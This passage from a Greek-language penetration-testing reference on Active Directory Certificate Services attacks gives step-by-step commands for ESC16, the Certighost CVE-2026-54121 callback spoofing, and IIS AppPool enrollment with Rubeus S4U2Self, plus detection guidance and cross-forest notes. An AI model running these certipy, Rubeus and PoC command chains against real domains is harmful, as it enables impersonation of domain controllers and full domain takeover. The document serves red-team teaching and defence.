**Βήμα 4: Ζητήστε πιστοποιητικό ως ο χρήστης «θύμα» από ένα πρότυπο ελέγχου ταυτότητας πελάτη στο οποίο μπορεί να εγγραφεί ο λογαριασμός (π.χ. «User»), στην CA που έχει διαμορφωθεί για ESC16.** Η CA παραλείπει την επέκταση ασφαλείας SID από το πιστοποιητικό που εκδίδεται, αλλά αυτό από μόνο του δεν θεμελιώνει μια λειτουργική αντιστοίχιση ελέγχου ταυτότητας. Ορίστε τη μεταβλητή περιβάλλοντος της κρυφής μνήμης διαπιστευτηρίων Kerberos (εντολή κελύφους):

```bash
export KRB5CCNAME=victim.ccache
```

Στη συνέχεια, ζητήστε το πιστοποιητικό:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Βήμα 5: Επαναφέρετε το UPN του λογαριασμού «θύματος».**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Βήμα 6: Σε έναν παλαιότερο KDC ή σε KDC λειτουργίας συμβατότητας που δέχεται αυτήν την αδύναμη αντιστοίχιση, πραγματοποιήστε έλεγχο ταυτότητας ως διαχειριστής-στόχος.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Αντικατάσταση ταυτότητας μέσω callback LDAP/LSA chase από κακόβουλο χρήστη (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Επεξήγηση

Το **Certighost** εκμεταλλεύεται μια **διαδρομή enrollment chase / callback του AD CS** , όπου η CA εμπιστεύεται χαρακτηριστικά αιτήματος που παρέχονται από τον αιτούντα για να προσδιορίσει την ταυτότητα που θα περιληφθεί στο εκδοθέν πιστοποιητικό. Στο δημόσιο PoC, το ειδικά διαμορφωμένο αίτημα περιλαμβάνει:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: κεντρικός υπολογιστής/IP που ελέγχει ο εισβολέας και με τον οποίο θα επικοινωνήσει η CA
- **`rmd`**: το **όνομα DNS του ελεγκτή τομέα-στόχου** που θα υποδυθεί

Αν η CA ακολουθήσει αυτήν τη διαδρομή chase, θα συνδεθεί με τον εισβολέα μέσω **SMB/LSA (`445`)** και **LDAP (`389`)**. Ο εισβολέας χρησιμοποιεί έναν **πραγματικό λογαριασμό υπολογιστή** (συνήθως δημιουργημένο μέσω του προεπιλεγμένου **`ms-DS-MachineAccountQuota`**), ώστε η συνεδρία callback να πραγματοποιεί έλεγχο ταυτότητας ως έγκυρη οντότητα του τομέα, αλλά οι κακόβουλες υπηρεσίες επιστρέφουν τα χαρακτηριστικά ταυτότητας του **ελεγκτή τομέα-στόχου** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Αν η CA **δεν συνδέει κρυπτογραφικά την ταυτότητα που επιστρέφεται με την οντότητα callback που πραγματοποίησε τον έλεγχο ταυτότητας**, μπορεί να εκδώσει πιστοποιητικό για τον **Ελεγκτή τομέα** , παρόλο που η συνεδρία πραγματοποίησε έλεγχο ταυτότητας ως ο λογαριασμός υπολογιστή που ελέγχει ο εισβολέας. Αυτό καθιστά το σφάλμα εννοιολογικά διαφορετικό από το **Certifried**: αντί να τροποποιεί χαρακτηριστικά του AD, όπως το `dNSHostName`, ο εισβολέας **αντικαθιστά δεδομένα ταυτότητας κατά την επίλυση callback της CA**.<sup>[[2]](#references)</sup>

**Χρήσιμες προϋποθέσεις:**

- **Διαπιστευτήρια τομέα** με χαμηλά δικαιώματα
- Δυνατότητα **δημιουργίας ή επαναχρησιμοποίησης λογαριασμού υπολογιστή**
- Δυνατότητα δικτυακής πρόσβασης από την **CA** στις ελεγχόμενες από τον εισβολέα **θύρες `389` και `445`**
- Ευάλωτη / μη ενημερωμένη διαδρομή αιτήματος CA (η ενημέρωση της Microsoft στις **14 Ιουλίου 2026** πρόσθεσε **επικύρωση DC για το `cdc`** , καθώς και **σύγκριση επιλυμένων SID**)

Το παραγόμενο **`.pfx`** μπορεί στη συνέχεια να χρησιμοποιηθεί για **PKINIT**, δημιουργώντας ένα **`.ccache`** και, στη ροή του δημοσιευμένου PoC, το **NT hash του ελεγκτή τομέα-στόχου**, το οποίο συνήθως αρκεί για **πλήρη παραβίαση του τομέα**.

### <span class="translation-source-anchor" id="abuse-9"></span>Κατάχρηση

Το δημόσιο PoC αυτοματοποιεί ολόκληρη την αλυσίδα:<sup>[[1]](#references)</sup>

1. Δημιουργήστε ή επαναχρησιμοποιήστε έναν **λογαριασμό υπολογιστή** που ελέγχει ο εισβολέας.
2. Εκκινήστε **κακόβουλους ακροατές LDAP και SMB/LSA** στις θύρες `389` και `445`.
3. Υποβάλετε ένα αίτημα πιστοποιητικού που περιέχει ελεγχόμενα από τον εισβολέα χαρακτηριστικά **`cdc`** και χαρακτηριστικά του στόχου **`rmd`** .
4. Αφήστε την CA να αυθεντικοποιηθεί στους κακόβουλους ακροατές ως ο ελεγχόμενος λογαριασμός υπολογιστή, αλλά απαντήστε στις αναζητήσεις ταυτότητας με τα χαρακτηριστικά του **DC-στόχου** .
5. Λάβετε ένα υπογεγραμμένο από την CA **πιστοποιητικό DC** και, στη συνέχεια, χρησιμοποιήστε το για **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Χρήσιμες σημαίες εκτέλεσης από το PoC:

- `--listener <ip>`: επιλέξτε ρητά τη διεύθυνση IP callback που ανακοινώνεται στο `cdc`
- `--computer-name <NAME$>`: επαναχρησιμοποιήστε έναν υπάρχοντα λογαριασμό υπολογιστή αντί να δημιουργήσετε νέο

**Λειτουργικές σημειώσεις:**

- Το PoC απαιτεί **δικαιώματα root** , επειδή δεσμεύει τις **προνομιούχες θύρες** `389` και `445`.
- Η επιτυχής εκμετάλλευση δημιουργεί τοπικά ένα **DC `.pfx`** και ένα **Kerberos `.ccache`** .
- Επειδή το πιστοποιητικό αντιστοιχεί σε λογαριασμό **Ελεγκτή τομέα**, οι επόμενες ενέργειες μπορεί να περιλαμβάνουν **αυθεντικοποίηση Kerberos βάσει πιστοποιητικού**, **DCSync** και επαναχρησιμοποίηση του ανακτημένου **NT hash του λογαριασμού υπολογιστή**.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Εγγραφή μηχανισμού IIS AppPool ως Administrator στον ίδιο κεντρικό υπολογιστή

Ένα pool IIS που εκτελείται ως `ApplicationPoolIdentity` χρησιμοποιεί τον **λογαριασμό υπολογιστή** του κεντρικού υπολογιστή για εξερχόμενη πρόσβαση σε πόρους δικτύου. Επομένως, η εκτέλεση κώδικα ως `IIS AppPool\<POOL>` παραμένει χαμηλών προνομίων στο τοπικό token, αλλά μπορεί να υποβάλει ένα αίτημα AD CS, το οποίο η CA αυθεντικοποιεί ως `HOST$`· πρόκειται για μετάβαση εξερχόμενης ταυτότητας, όχι για πλαστοπροσωπία token ή τοπική κλιμάκωση προνομίων τύπου Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Αυτή η αλυσίδα απαιτεί κεντρικό υπολογιστή IIS συνδεδεμένο στον τομέα, Enterprise CA προσβάσιμη μέσω RPC, δημοσιευμένο πρότυπο αυθεντικοποίησης υπολογιστή για το οποίο ο υπολογιστής έχει δικαιώματα εγγραφής, υποστήριξη PKINIT και δυνατότητα πρόσβασης σε KDC/SMB. Μια προσαρμοσμένη ταυτότητα pool αλλάζει το εξερχόμενο principal, επομένως επιβεβαιώστε ότι το pool χρησιμοποιεί πράγματι `ApplicationPoolIdentity` πριν υποθέσετε ότι είναι `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Εγγραφή με κλειδί ελεγχόμενο από τον εισβολέα

Δημιουργήστε το ζεύγος κλειδιών και το CSR εκτός του διακομιστή IIS και διατηρήστε το ιδιωτικό κλειδί. Υποβάλετε **μόνο το CSR** από τον παραβιασμένο worker. Το [PoC ASPX Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) δημιουργεί ένα αντικείμενο `CertificateAuthority.Request`, ορίζει `CertificateTemplate:Machine`, καλεί το `ICertRequest::Submit` και επιστρέφει το πιστοποιητικό που εκδόθηκε. Χρησιμοποιήστε τη συμβολοσειρά ρύθμισης της CA `CAHOST\CA-NAME`· ένα κανονικό πρότυπο `Machine` δημιουργεί το θέμα από το AD, επομένως δεν απαιτούνται δεδομένα θέματος/SAN που παρέχει ο αιτών.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Συνδυάστε το πιστοποιητικό που επιστράφηκε με το **αντίστοιχο διατηρημένο κλειδί**. Η εντολή `certutil -MergePFX machine_cert.cer machine_cert.pfx` λειτουργεί μόνο όταν τα Windows μπορούν ήδη να συσχετίσουν το πιστοποιητικό με ένα προσβάσιμο ιδιωτικό κλειδί· για ξεχωριστά αρχεία PEM, δημιουργήστε ρητά ένα PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Χρησιμοποιήστε το PFX για PKINIT και διατηρήστε το TGT του υπολογιστή που επιστράφηκε ως base64, αντί να το εισαγάγετε αμέσως:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self και αντικατάσταση υπηρεσίας στον ίδιο κεντρικό υπολογιστή

Το S4U2Self επιτρέπει σε μια υπηρεσία να λάβει ένα εισιτήριο **για την ίδια** που περιέχει δεδομένα εξουσιοδότησης άλλου χρήστη. Με το TGT του υπολογιστή, το Rubeus μπορεί να ζητήσει αυτό το εισιτήριο για έναν προνομιούχο χρήστη, να αντικαταστήσει το όνομα της υπηρεσίας στο KRB-CRED που επιστρέφεται με CIFS και να το εισαγάγει. Αυτός είναι ο τοπικός μηχανισμός «ανάθεσης στον εαυτό σου»: δεν απαιτεί S4U2Proxy ούτε εγγραφή `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Το τροποποιημένο εισιτήριο μπορεί να χρησιμοποιηθεί μόνο από υπηρεσίες στον **ίδιο λογαριασμό/κλειδί υπολογιστή** (εδώ, το CIFS στο `HOST`). Δεν είναι επαναχρησιμοποιήσιμο εισιτήριο Administrator για άλλους υπολογιστές του τομέα. Επίσης, το αποτέλεσμα που παρουσιάζεται είναι προνομιούχα πρόσβαση SMB/συστήματος αρχείων ως Administrator· η απόκτηση μιας τοπικής διεργασίας `NT AUTHORITY\SYSTEM` εξακολουθεί να απαιτεί ξεχωριστό βήμα απομακρυσμένης εκτέλεσης.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Εντοπισμός και ενίσχυση της ασφάλειας

- Στην CA, συσχετίστε τα συμβάντα Certification Services **4886** (λήψη αιτήματος) και **4887** (έκδοση) για μη αναμενόμενα αιτήματα προτύπου `Machine` από λογαριασμούς διακομιστών IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Στους DC, το συμβάν **4768** περιλαμβάνει πεδία πιστοποιητικού όταν χρησιμοποιείται προέλεγχος ταυτότητας με πιστοποιητικό· ενεργοποιήστε ειδοποίηση για ασυνήθιστα αιτήματα PKINIT TGT για λογαριασμούς διακομιστών ιστού. Στη συνέχεια, εξετάστε αιτήματα **4769** που αφορούν προνομιούχα πλαστοπροσωπούμενη ταυτότητα και τον ίδιο κεντρικό υπολογιστή. Επειδή το Rubeus `/altservice` ξαναγράφει το όνομα υπηρεσίας του KRB-CRED από την πλευρά του πελάτη, μην απαιτείτε το όνομα υπηρεσίας 4769 από την πλευρά του DC να είναι `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Αναζητήστε το `w3wp.exe` να αποκτά πρόσβαση σε τελικά σημεία RPC της CA, μη αναμενόμενη δημιουργία αρχείων ASPX, πρόσβαση σε διαχειριστικά κοινόχρηστα στοιχεία με έλεγχο ταυτότητας Kerberos και δραστηριότητα εξαγωγής μυστικών. Περιορίστε, όπου είναι δυνατό, την πρόσβαση του επιπέδου εφαρμογών σε CA RPC/KDC/SMB και καταργήστε δικαιώματα εγγραφής υπολογιστών ή πρότυπα ελέγχου ταυτότητας μηχανημάτων που δεν απαιτούνται λειτουργικά.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Παραβίαση δασών με πιστοποιητικά, εξηγημένη με παθητική σύνταξη

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Κατάρρευση των σχέσεων εμπιστοσύνης μεταξύ δασών από παραβιασμένες CA

Η διαμόρφωση για **εγγραφή μεταξύ δασών** γίνεται σχετικά απλή. Το **πιστοποιητικό της ριζικής CA** από το δάσος πόρων **δημοσιεύεται στα δάση λογαριασμών** από διαχειριστές, ενώ τα πιστοποιητικά της **εταιρικής CA** από το δάσος πόρων **προστίθενται στους περιέκτες `NTAuthCertificates` και AIA σε κάθε δάσος λογαριασμών**. Για διευκρίνιση, αυτή η διάταξη παρέχει στην **CA του δάσους πόρων πλήρη έλεγχο** όλων των άλλων δασών για τα οποία διαχειρίζεται την PKI. Αν αυτή η CA **παραβιαστεί από εισβολείς**, θα μπορούσαν να **πλαστογραφήσουν** πιστοποιητικά για όλους τους χρήστες τόσο του δάσους πόρων όσο και των δασών λογαριασμών, καταρρίπτοντας έτσι το όριο ασφαλείας του δάσους.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Παραχώρηση δικαιωμάτων εγγραφής σε αλλοδαπές οντότητες ασφαλείας

Σε περιβάλλοντα πολλών δασών, απαιτείται προσοχή με τις εταιρικές CA που **δημοσιεύουν πρότυπα πιστοποιητικών** τα οποία παρέχουν σε **Authenticated Users ή αλλοδαπές οντότητες ασφαλείας** (χρήστες/ομάδες εκτός του δάσους στο οποίο ανήκει η εταιρική CA) **δικαιώματα εγγραφής και επεξεργασίας**.\
Κατά τον έλεγχο ταυτότητας μέσω σχέσης εμπιστοσύνης, η AD προσθέτει το **SID του Authenticated Users** στο διακριτικό του χρήστη. Επομένως, εάν ένας τομέας διαθέτει εταιρική CA με πρότυπο που **παρέχει δικαιώματα εγγραφής στους Authenticated Users**, ένας χρήστης από διαφορετικό δάσος θα μπορούσε ενδεχομένως να **εγγραφεί στο πρότυπο**. Ομοίως, εάν ένα πρότυπο **παρέχει ρητά δικαιώματα εγγραφής σε αλλοδαπή οντότητα ασφαλείας**, δημιουργείται έτσι μια **σχέση ελέγχου πρόσβασης μεταξύ δασών**, η οποία επιτρέπει σε μια οντότητα ασφαλείας από ένα δάσος να **εγγραφεί σε πρότυπο άλλου δάσους**.

Και τα δύο σενάρια οδηγούν σε **αύξηση της επιφάνειας επίθεσης** από το ένα δάσος στο άλλο. Ένας εισβολέας θα μπορούσε να εκμεταλλευτεί τις ρυθμίσεις του προτύπου πιστοποιητικού για να αποκτήσει πρόσθετα προνόμια σε έναν αλλοδαπό τομέα.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Αποθετήριο PoC των aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Τεχνική ανάλυση του Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Ιστολόγιο της SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Πιστοποιημένα εκ των προτέρων: Κατάχρηση των υπηρεσιών πιστοποιητικών του Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, γραφικό περιβάλλον BloodHound, νέες μέθοδοι ελέγχου ταυτότητας και αιτημάτων και άλλα](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Διαπιστευτήρια Shadow: Κατάχρηση της αντιστοίχισης λογαριασμών μέσω Key Trust για την κατάληψη λογαριασμού](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Η ιστορία της βελτιωμένης (κατά)χρήσης κλειδιών](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Αναμετάδοση προς τις υπηρεσίες πιστοποιητικών AD μέσω RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: Πρόσβαση σε κέλυφος στην αρχή έκδοσης πιστοποιητικών ADCS με YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Τεχνική κατάχρησης ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Τεχνική κατάχρησης ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki του Certipy – Κλιμάκωση προνομίων (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: Δεν είναι απλώς άλλη μία ευπάθεια ESC του AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: Εσφαλμένη ρύθμιση και εκμετάλλευση](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Επανεξετάζοντας το «Delegate 2 Thyself»](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC εγγραφής IIS AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Κλιμάκωση προνομίων από το IIS AppPool μέσω του τελικού σημείου RPC του AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Ταυτότητες χώρου συγκέντρωσης εφαρμογών](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Ανοιχτές προδιαγραφές Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – Εντολή pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Υπηρεσίες πιστοποίησης ελέγχου](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Συμβάν 4768: Ζητήθηκε ένα εισιτήριο ελέγχου ταυτότητας Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Συμβάν 4769: Ζητήθηκε ένα εισιτήριο υπηρεσίας Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – Εργαλειοθήκη εκμετάλλευσης AD CS για PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
